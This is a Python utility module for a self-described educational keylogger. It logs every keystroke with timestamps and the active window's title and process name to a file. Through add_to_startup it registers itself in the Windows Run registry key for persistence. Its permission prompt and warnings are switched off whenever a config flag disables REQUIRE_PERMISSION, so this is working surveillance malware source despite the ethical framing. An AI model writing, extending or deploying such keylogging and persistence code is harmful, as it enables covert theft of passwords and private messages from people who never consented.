"""
Utility functions for the Simple Keylogger
Educational Project - Use Ethically and Responsibly
"""

import os
import sys
import time
import platform
import winreg
from datetime import datetime
from config import *

def check_permission():
    """
    Check if user has granted permission to run the keylogger
    Returns True if permission is granted, False otherwise
    """
    if not REQUIRE_PERMISSION:
        return True
    
    permission_file = get_permission_file_path()
    
    if os.path.exists(permission_file):
        try:
            with open(permission_file, 'r') as f:
                content = f.read().strip()
                if content == "PERMISSION_GRANTED":
                    return True
        except:
            pass
    
    return False

def request_permission():
    """
    Request permission from the user to run the keylogger
    Returns True if permission is granted, False otherwise
    """
    print("\n" + "="*60)
    print("⚠️  ETHICAL KEYLOGGER - PERMISSION REQUIRED ⚠️")
    print("="*60)
    print("\nThis keylogger is for EDUCATIONAL PURPOSES ONLY.")
    print("It will capture and log all keystrokes.")
    print("\nIMPORTANT:")
    print("- Only use on systems you own")
    print("- Never use for malicious purposes")
    print("- Respect privacy and legal boundaries")
    print("- Stop immediately if requested")
    
    while True:
        response = input("\nDo you grant permission to run this keylogger? (yes/no): ").lower().strip()
        
        if response in ['yes', 'y']:
            # Create permission file
            try:
                with open(get_permission_file_path(), 'w') as f:
                    f.write("PERMISSION_GRANTED")
                print("\n✅ Permission granted. Keylogger will start...")
                return True
            except Exception as e:
                print(f"❌ Error creating permission file: {e}")
                return False
        elif response in ['no', 'n']:
            print("\n❌ Permission denied. Exiting...")
            return False
        else:
            print("Please enter 'yes' or 'no'.")

def revoke_permission():
    """Remove the permission file"""
    try:
        permission_file = get_permission_file_path()
        if os.path.exists(permission_file):
            os.remove(permission_file)
            print("✅ Permission revoked.")
    except Exception as e:
        print(f"❌ Error revoking permission: {e}")

def get_active_window_info():
    """
    Get information about the currently active window
    Returns window title and process name
    """
    try:
        import psutil
        import win32gui
        import win32process
        
        # Get active window handle
        hwnd = win32gui.GetForegroundWindow()
        
        # Get window title
        window_title = win32gui.GetWindowText(hwnd)
        
        # Get process ID and name
        try:
            _, pid = win32process.GetWindowThreadProcessId(hwnd)
            process_name = psutil.Process(pid).name()
        except:
            process_name = "Unknown"
        
        return window_title, process_name
    except ImportError:
        return "Unknown", "Unknown"
    except Exception:
        return "Unknown", "Unknown"

def format_timestamp():
    """Format current timestamp for logging"""
    return datetime.now().strftime("%Y-%m-%d %H:%M:%S")

def format_key(key):
    """
    Format a key press for logging
    Handles special keys and regular characters
    """
    key_str = str(key)
    
    # Handle special keys
    if key_str in SPECIAL_KEYS:
        return SPECIAL_KEYS[key_str]
    
    # Handle regular characters
    if key_str.startswith("'") and key_str.endswith("'"):
        return key_str[1:-1]  # Remove quotes
    
    # Handle other special cases
    if key_str.startswith("Key."):
        return f"[{key_str[4:].upper()}]"
    
    return key_str

def log_entry(key, log_file, include_timestamp=True, include_app=True):
    """
    Log a key press entry to the specified file
    """
    try:
        timestamp = format_timestamp() if include_timestamp else ""
        app_info = ""
        
        if include_app:
            window_title, process_name = get_active_window_info()
            app_info = f" | {process_name}: {window_title[:50]}"
        
        entry = f"{timestamp} | {format_key(key)}{app_info}\n"
        
        with open(log_file, 'a', encoding='utf-8') as f:
            f.write(entry)
            
    except Exception as e:
        print(f"❌ Error logging key: {e}")

def check_log_file_size(log_file, max_size_mb=MAX_LOG_SIZE_MB):
    """
    Check if log file size exceeds maximum allowed size
    Returns True if size is OK, False if it exceeds limit
    """
    try:
        if os.path.exists(log_file):
            size_mb = os.path.getsize(log_file) / (1024 * 1024)
            return size_mb < max_size_mb
        return True
    except:
        return True

def add_to_startup():
    """
    Add the keylogger to Windows startup
    Returns True if successful, False otherwise
    """
    if platform.system() != "Windows":
        print("❌ Startup registration only supported on Windows")
        return False
    
    try:
        import winreg
        
        # Get the path to the current script
        script_path = os.path.abspath(sys.argv[0])
        python_path = sys.executable
        
        # Create the command to run the script
        command = f'"{python_path}" "{script_path}"'
        
        # Open the registry key
        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            STARTUP_REGISTRY_KEY,
            0,
            winreg.KEY_SET_VALUE
        )
        
        # Set the value
        winreg.SetValueEx(
            key,
            STARTUP_VALUE_NAME,
            0,
            winreg.REG_SZ,
            command
        )
        
        winreg.CloseKey(key)
        print("✅ Added to Windows startup")
        return True
        
    except Exception as e:
        print(f"❌ Error adding to startup: {e}")
        return False

def remove_from_startup():
    """
    Remove the keylogger from Windows startup
    Returns True if successful, False otherwise
    """
    if platform.system() != "Windows":
        return False
    
    try:
        import winreg
        
        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            STARTUP_REGISTRY_KEY,
            0,
            winreg.KEY_SET_VALUE
        )
        
        winreg.DeleteValue(key, STARTUP_VALUE_NAME)
        winreg.CloseKey(key)
        
        print("✅ Removed from Windows startup")
        return True
        
    except Exception as e:
        print(f"❌ Error removing from startup: {e}")
        return False

def emergency_stop():
    """Emergency stop function"""
    print("\n🛑 EMERGENCY STOP ACTIVATED")
    print("Keylogger is stopping...")
    revoke_permission()
    sys.exit(0)

def print_status(log_file, start_time):
    """
    Print current status of the keylogger
    """
    elapsed = time.time() - start_time
    hours = int(elapsed // 3600)
    minutes = int((elapsed % 3600) // 60)
    seconds = int(elapsed % 60)
    
    print(f"\n📊 Keylogger Status:")
    print(f"   Log file: {log_file}")
    print(f"   Running time: {hours:02d}:{minutes:02d}:{seconds:02d}")
    print(f"   Log size: {os.path.getsize(log_file) / 1024:.1f} KB")
    print(f"   Emergency stop: Ctrl+Alt+K")
    print(f"   Press Ctrl+C to stop normally") 